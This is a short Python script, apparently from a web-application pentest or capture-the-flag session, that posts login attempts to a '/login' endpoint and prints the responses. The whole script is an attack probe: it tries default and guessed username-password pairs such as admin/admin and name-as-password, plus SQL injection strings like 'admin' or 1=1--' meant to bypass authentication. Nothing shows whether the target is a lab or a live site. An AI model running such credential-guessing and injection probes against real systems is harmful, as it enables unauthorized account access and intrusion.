from h import S, txt
s=S()
tests=[("admin","admin"),("admin","123456"),("yunbai","yunbai"),("butty","butty"),("alalei","alalei"),
("yunbai","123456"),("yunbai","password"),("admin\'--","x"),("admin\' or 1=1--","x"),("yunbai\' or \'1\'=\'1","x"),("yunbai\" or \"1\"=\"1","x")]
for u,p in tests:
    s2=S()
    st,hd,bd=s2.post("/login",{"username":u,"password":p})
    print(repr(u),repr(p),st,hd.get("Location"),txt(bd)[:150].replace("\n"," ") if st==200 else "")
